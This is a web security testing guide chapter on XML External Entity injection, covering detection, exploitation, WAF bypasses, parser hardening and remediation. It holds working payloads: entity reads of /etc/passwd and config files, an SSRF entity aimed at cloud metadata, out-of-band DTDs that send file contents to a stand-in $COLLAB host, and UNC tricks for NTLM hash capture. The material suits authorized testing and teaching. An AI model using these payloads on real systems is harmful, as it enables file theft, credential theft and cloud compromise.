# 07 — XML External Entity Injection (XXE)

> **Level:** Zero → Research · **Impact:** File read → SSRF → credential/cloud access → NTLM relay → (rarely) RCE · **CWE-611** · **OWASP A05:2021 (Security Misconfiguration)**

---

## TL;DR

XML parsers can resolve **external entities** — references inside a DTD that point to local files, URLs, or network shares. When an application parses attacker-supplied XML with a parser that allows DTDs/external entities, the attacker can make the parser read files, perform server-side requests, trigger out-of-band callbacks, or exhaust resources. XML hides behind SOAP, SAML, SVG, DOCX/XLSX/ODT, RSS, sitemaps, XHTML, and many "just JSON" APIs that also accept XML. Fix: disable DTD processing and external entity resolution in every parser (config is library-specific), or use a data-only format.

---

## 1. First principles

### 1.1 DTDs and entities

XML allows a **Document Type Definition** at the top:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE note [
  <!ENTITY company "Example Corp">
]>
<note><to>&company;</to></note>
```

An **external entity** points to a URI:

```xml
<!DOCTYPE x [
  <!ENTITY ext SYSTEM "file:///etc/passwd">
]>
<x>&ext;</x>
```

When the parser resolves `&ext;`, it reads the file and substitutes its contents into the document → the application may return it, store it, or include it in an error.

- **Parameter entities** (`%name;`) are used inside DTDs, including in external DTDs — needed for OOB exfiltration when the document's internal DTD cannot reference other parameters.
- **General entities** (`&name;`) are used in the document body.
- `SYSTEM "file://..."` / `SYSTEM "http://..."` / `PUBLIC "id" "uri"`.

### 1.2 Why it happens

- Parsers default to unsafe behavior in several ecosystems (Java `DocumentBuilderFactory`, .NET `XmlDocument`/`XmlReader` defaults historically, PHP libxml with `LIBXML_NOENT`/DTD loading, Python `lxml` with `resolve_entities=True`, Ruby Nokogiri with `NOENT`, Node `libxmljs`).
- Applications accept XML for import/API/config, or parse files (SVG, Office docs, PDF metadata) with XML inside.
- WAFs focus on SQLi/XSS and ignore XML bodies or parse them differently.
- "We don't use XML" but SAML, RSS, sitemaps, SVG avatars, DOCX import, or SOAP endpoints are XML.

### 1.3 Variants

| Variant | You see | Use when |
|---|---|---|
| **In-band classic** | File content in response/fields | Server returns parsed values |
| **Error-based** | File content inside an error message | Error pages visible; entities can't be shown directly |
| **Blind OOB (HTTP/FTP/SMB)** | Callback to `$COLLAB` with extracted data | No output at all |
| **SSRF via XXE** | Server fetches internal URL / metadata | XML parser allows HTTP entities |
| **XInclude** | File read via `<xi:include>` | DTD disabled but XInclude enabled |
| **Parameter entity + external DTD** | OOB exfil when inline DTD filtered | Blind tests |
| **Billion laughs / quadratic blowup** | Memory/CPU exhaustion | **DoS — do not run on production** |

---

## 2. Where it lives

| Surface | XML entry point | Notes |
|---|---|---|
| SOAP / legacy XML APIs | `Content-Type: text/xml` or `application/xml` | Even JSON-first APIs may support XML |
| File uploads | `.svg`, `.docx`, `.xlsx`, `.pptx`, `.odt`, `.rss`, `.xml`, `.xhtml`, `.svgz` | Parser may run on upload, preview, or conversion |
| SSO | SAMLResponse (base64 XML) | See [14](14-auth-session-jwt-oauth-saml.md) |
| Feeds/importers | RSS/Atom, sitemaps, product feeds (Google Merchant), Excel XML | Background workers; blind |
| Config / data import | XML settings, rules, workflows | Enterprise integrations |
| PDF / office converters | DOCX/SVG → PDF/PNG | Server-side renderers, LibreOffice, ImageMagick |
| API payloads | `application/xml`, `text/xml`, content negotiation | `Accept: application/xml` |
| SVG avatars | uploaded SVG rendered inline or rasterized | XSS + XXE + SSRF |
| SAML metadata | consuming IdP metadata URL | SSRF + XXE |
| WebDAV/XML-RPC | `/xmlrpc.php`, CMS endpoints | WordPress/legacy |

---

## 3. Detection ladder

### Level 0 — Find XML inputs

- Send `Content-Type: application/xml` to JSON endpoints; check if the server accepts it (`Accept: application/xml`, `.xml` extension, SOAPAction).
- Look for upload/preview features accepting SVG/DOCX/XLSX, RSS feeds, SAML, sitemaps, XML import/export.
- Send malformed XML (`<x>`) and look for parser-specific errors (Java `SAXParseException`, .NET `XmlException`, libxml warnings) — fingerprint the parser.

### Level 1 — Classic file read

```xml
<?xml version="1.0"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<test>&xxe;</test>
```

Try `/etc/passwd`, `/etc/hostname`, `C:\Windows\win.ini`, `/proc/self/environ`. For file uploads (SVG/DOCX), embed in the right XML part.

### Level 2 — Confirmation when output is hidden

- **Error-based:** reference a missing file or a directory; error text may include content or confirm file access.
- **OOB:** external DTD pointing to `$COLLAB` (see payloads). Confirm callback (DNS/HTTP/FTP) with unique subdomain.
- **SSRF:** `SYSTEM "http://$COLLAB/xxe"` — if the server fetches it, you have at least SSRF; try `http://169.254.169.254/...` only in authorized scope.
- **Time:** `SYSTEM "file:///dev/random"` can hang parsing — avoid production DoS; use only lab.

### Level 3 — Characterize

- Which entities work: general, parameter, external DTD?
- Is the parser resolving local files, HTTP, FTP, UNC?
- Is outbound traffic allowed (OOB)?
- Is the result stored and viewable elsewhere (profile, export, error log)?
- Parser/library version and default config.

### Level 4 — Edge cases

- DTD blocked → XInclude; UTF-16/UTF-7 encoded XML; `jar:`/`netdoc:` schemes (Java); local DTD error-based; CDATA wrappers.
- WAFs may block `<!DOCTYPE`/`<!ENTITY` → encode body as UTF-16 with BOM, split entities via parameter entities, use XInclude, use SVG/DOCX wrapper.

---

## 4. Exploitation ladder

### 4.1 File read (minimal proof)

Read a harmless file unique to the server (e.g., `/etc/hostname`) before `/etc/passwd`. Show the exact response and stop.

### 4.2 Source/config reading

```xml
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/config.php">
```

Decode base64 to get source/config. Other wrappers (`expect://`) usually require specific PHP config. With SSRF capability, read cloud metadata (only if in scope) via HTTP entity.

### 4.3 SSRF via XML

```xml
<!DOCTYPE x [<!ENTITY s SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<x>&s;</x>
```

Even when local file entities are blocked, HTTP entities may work. Chains directly to [chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md) if the target is a cloud instance and the engagement permits.

### 4.4 Blind OOB exfiltration

When the XML result is not displayed, use an external DTD hosted at `http://$COLLAB/evil.dtd` that defines a parameter entity reading the file and embedding it in a URL to `$COLLAB`:

`evil.dtd`:
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://$COLLAB/?d=%file;'>">
%eval;
%exfil;
```

XML request:
```xml
<!DOCTYPE x [<!ENTITY % dtd SYSTEM "http://$COLLAB/evil.dtd"> %dtd;]>
<x>test</x>
```

Caveats: file content must be URI-safe (no newlines/bad chars); use FTP where supported or PHP filter base64 when the parser is PHP; for multiline files use parameter-entity techniques/error-based/FTP.

### 4.5 NTLM relay (Windows / .NET)

If the parser resolves UNC paths and the target allows outbound SMB, pointing an entity to `\\$COLLAB\share\x` causes the service account to authenticate to your SMB listener (capture NetNTLMv2 hash; relay only within authorized scope). This is an impact chain, not a standalone proof; test in lab or with explicit permission.

### 4.6 XInclude (DTD blocked)

```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file:///etc/passwd" parse="text"/>
</root>
```

### 4.7 Office/SVG file wrappers

- **SVG:** put DOCTYPE/entity in the SVG then reference it inside `<text>&xxe;</text>` or a `<title>`; some renderers return rendered text in preview.
- **DOCX/XLSX/PPTX:** unzip, edit `word/document.xml` (or `xl/sharedStrings.xml`, `[Content_Types].xml`), add DOCTYPE and `&xxe;` in text, re-zip, upload. Test in authorized lab/import features.

### 4.8 DoS (do not run)

Billion laughs (`<!ENTITY a "lol">` exponentially nested) or large external entity expansion can crash parsers. **Not acceptable on production**; mention as a reason to fix, don't reproduce.

---

## 5. Payloads and contexts

### 5.1 Basic and parameter entity

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```

```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe;]>
```

### 5.2 External DTD exfil

```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://$COLLAB/evil.dtd"> %xxe;]>
```
`evil.dtd` (HTTP callback variant):
```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % all "<!ENTITY send SYSTEM 'http://$COLLAB/?x=%file;'>">
%all;
%send;
```

### 5.3 Error-based (external DTD)

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

### 5.4 XInclude

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

### 5.5 Encodings

- **UTF-16:** prefix body with BOM `FF FE` (LE) or `FE FF` (BE) and encode as UTF-16; some WAFs don't decode.
- **UTF-7:** `+ADw-!DOCTYPE...` historically bypassed filters; rarely parsed by modern XML libraries.
- **CDATA wrapper** (when parameter entity inside entity body causes parse errors): define `%start "<![CDATA["`, `%end "]]>"`, etc.

---

## 6. Bypass matrix

| Defense | What it blocks | Bypass idea | Example |
|---|---|---|---|
| `DOCTYPE` keyword/WAF filter | Inline DTD | External DTD via parameter entity (still needs a `DOCTYPE` declaration), XInclude, UTF-16 encoding | UTF-16 BOM body; `<xi:include>` |
| `ENTITY` keyword filter | Entities | Parameter entities, XInclude, character references | `%xxe;` |
| DTD disabled, XInclude enabled | DTD parsing | `xi:include` | §5.4 |
| External entities disabled, XInclude enabled | general entities | XInclude file read | same |
| Local file only blocked, HTTP allowed | file:// | HTTP entity → SSRF | metadata/internal |
| HTTP egress blocked | HTTP entity | FTP/UNC (Windows), error-based | `SYSTEM "ftp://..."` |
| Output not returned | in-band read | Blind OOB external DTD, error-based, SSRF-to-internal visible | §4.4 |
| WAF body inspection | raw XML | UTF-16/UTF-7, `Content-Type` variants, payload split across multipart fields or filenames | Test allowed types |
| Parser patches | classic XXE | Check XInclude, schemaLocation, `xml-stylesheet`, SVG/DOCX sub-parsers, SAML | per-library config |

**Library notes (verify on your lab — versions and defaults change):**

| Stack | Risk factors / hardening |
|---|---|
| Java (DOM/SAX/StAX) | `DocumentBuilderFactory` disables: `disallow-doctype-decl`, `external-general-entities=false`, `external-parameter-entities=false`, `load-external-dtd=false`, `XIncludeAware=false`, `FEATURE_SECURE_PROCESSING`; use `XMLInputFactory.SUPPORT_DTD=false`; StAX `IS_SUPPORTING_EXTERNAL_ENTITIES=false` |
| .NET | `XmlReaderSettings.DtdProcessing = Prohibit`, `XmlResolver = null`; `XmlDocument.XmlResolver = null`; avoid `XmlTextReader` default |
| PHP | `libxml_disable_entity_loader` (removed in PHP 8; libxml ≥2.9 disables external entity loading by default unless `LIBXML_NOENT` / `LIBXML_DTDLOAD`); audit explicit flags |
| Python | `defusedxml`; `lxml.etree.XMLParser(resolve_entities=False, no_network=True, dtd_validation=False, load_dtd=False)`; ElementTree stdlib does not resolve external entities but avoid `xml.etree` for untrusted XML without review |
| Node | `libxmljs` with `{ noblanks:true, noent:false, nonet:true }` (depends on version); many JS XML libs use libxml2 or sax parsers |
| Ruby (Nokogiri) | `NONET` (forbid network access) is on by default for XML parsing; `NOENT` (substitute entities) and `DTDLOAD` (load external subsets) are off by default and documented as unsafe for untrusted documents. Do not enable them, and avoid parsing untrusted XSLT with `DEFAULT_XSLT` (it includes both). Review `REXML`/`XML::Parser` separately |

---

## 7. Blind, OOB, and edge cases

- **OOB transports:** HTTP (most common), FTP (parser support, useful for multiline), DNS (entity hostname → resolver), SMB (Windows NTLM).
- **Error-based with local DTD:** when external DTD is blocked and errors are shown, point to a local DTD file and redefine an entity to echo file content in an error. Needs a known local DTD on the host (Linux distros have many) — this is parser-specific; keep it as an advanced lab technique.
- **Multi-line file exfil:** plain HTTP in a URL breaks on newlines; use PHP base64 filter if PHP, FTP if supported, or error-based. For `/etc/passwd` specifically some parsers accept; test.
- **Stored XXE:** upload/profile import parses XML and stores values; read happens later in an export/preview (blind to parser, then visible to you).
- **XInclude needs namespace** and parser support; it does not require DTD.
- **SVG served inline** can also produce XSS and SSRF via `<image href>`, independent of XXE.

---

## 8. Chains

| Primitive | Chain | Result |
|---|---|---|
| XXE file read | Read source/config → DB creds, API keys, cloud tokens | Internal access/cloud |
| XXE SSRF | `http://` entity → metadata | Cloud credentials ([chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md)) |
| XXE → UNC | SMB callback → NetNTLMv2 hash | Cracking/relay (authorized scope only) |
| XXE → SAML | SAML parser with XXE | Config/secret read |
| XXE + upload | DOCX/SVG parsing | File read where no XML API exists |
| XXE → SSRF → internal admin | Trusted internal requests | Admin actions |

---

## 9. Real-world patterns

1. **"JSON only" APIs accept XML** via content negotiation or framework defaults (Spring, JAXB, .NET formatters). Always test `Content-Type: application/xml`.
2. **File converters and previews** (DOCX/SVG/XLSX) are common XXE surfaces; the app may not think it "uses XML".
3. **SAML and SSO implementations** historically vulnerable; combine with signature issues ([14](14-auth-session-jwt-oauth-saml.md)).
4. **Blind XXE is still impactful** through SSRF and NTLM capture; a 200 vs 500 and a callback are enough to report.
5. **Remediation regressions:** new parsers added later without the hardening flags; legacy libraries with unsafe defaults.

---

## 10. Tooling

- **Burp Suite** + **Collaborator** for OOB; Repeater for payload tests.
- **XXEinjector** — automates OOB XXE exploitation (authorized only).
- **oxml_xxe** — embeds XXE payloads in DOCX/XLSX/SVG containers.
- **interactsh-client** — OOB callbacks.
- **ffuf/nuclei** — XML endpoints discovery; nuclei XXE templates (verify manually; some are noisy).
- **Local labs:** PortSwigger XXE labs, DVWA (XXE module in some versions), bWAPP, intentionally vulnerable XML parsers in custom scripts.

```bash
# Detect XML parsing on an endpoint (authorized)
curl -s -o /dev/null -w '%{http_code} %{content_type}\n' -X POST "https://$TARGET/api/import" \
  -H 'Content-Type: application/xml' --data '<?xml version="1.0"?><test/>'
```

---

## 11. Remediation

1. **Disable DTD handling and external entity resolution** in every XML parser (see library table). Prefer a wrapper API in your stack (e.g., `defusedxml`, safe XML factories) enforced by code review/lint.
2. **Reject XML where not required**; if only JSON is needed, don't enable XML formatters. If XML is required, use strict schema validation (XSD) with DTDs disabled.
3. **XInclude off** by default; audit features that enable it.
4. **Disable external network access for parsers** (defense in depth) and block metadata/link-local egress.
5. **Avoid returning raw parser errors**; log details server-side only.
6. **File upload sanitization:** for SVG, rasterize/re-encode or serve as text; for Office docs, parse with hardened libs or convert in sandboxed workers.
7. **Add unit tests** that feed XXE payloads and assert no resolution; dependency checks for parser CVEs.

---

## 12. Checklist

- [ ] Enumerated XML entry points: content-types, uploads (SVG/DOCX/XLSX), feeds, SAML, SOAP, XML-RPC
- [ ] Baseline + malformed XML to fingerprint parser
- [ ] Tested classic external entity file read (`/etc/passwd`, win.ini)
- [ ] Tested parameter entities, external DTD, error-based, XInclude
- [ ] Tested OOB callback with `$COLLAB` (HTTP/FTP/DNS/SMB)
- [ ] Tested encoded XML (UTF-16/UTF-7) and WAF bypass variants
- [ ] Tested SSRF via HTTP entity; did not access out-of-scope internal data
- [ ] Did not run DoS/billion laughs on production
- [ ] Minimal proof captured; sensitive content redacted
- [ ] Report includes parser/library, payload, impact, remediation config

---

## 13. Labs and references

- **PortSwigger Web Security Academy** — XXE labs (file retrieval, SSRF, blind OOB, error-based, XInclude).
- **OWASP XXE Prevention Cheat Sheet**, OWASP WSTG-INPV-07.
- **CWE-611**, OWASP Top 10 A05.
- `defusedxml` docs; Java JAXP security guide; .NET `XmlReaderSettings`; libxml2 entity loader docs.
- **XXEinjector**, **oxml_xxe**, **PayloadsAllTheThings/XXE Injection**.

**Next:** [08 LFI, RFI, and traversal](08-lfi-rfi-traversal.md) · [Chains: SSRF → cloud](../chains/01-ssrf-to-cloud.md) · [Payload card](../payloads/xxe.md) · [Payload card: SSRF](../payloads/ssrf.md)
